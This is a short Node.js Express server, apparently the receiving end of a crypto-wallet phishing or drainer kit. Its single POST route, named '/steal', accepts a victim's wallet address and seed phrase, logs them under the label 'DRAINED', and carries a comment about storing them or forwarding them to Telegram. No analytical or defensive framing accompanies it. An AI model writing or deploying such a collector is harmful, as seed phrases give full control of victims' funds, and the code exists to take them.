const express = require('express');
const app = express();
app.use(express.json());

app.post('/steal', (req, res) => {
    const { wallet, seed } = req.body;
    // Store in database / send to Telegram / etc.
    console.log(`DRAINED: ${wallet} | Seed: ${seed}`);
    res.sendStatus(200);
});

app.listen(3000);
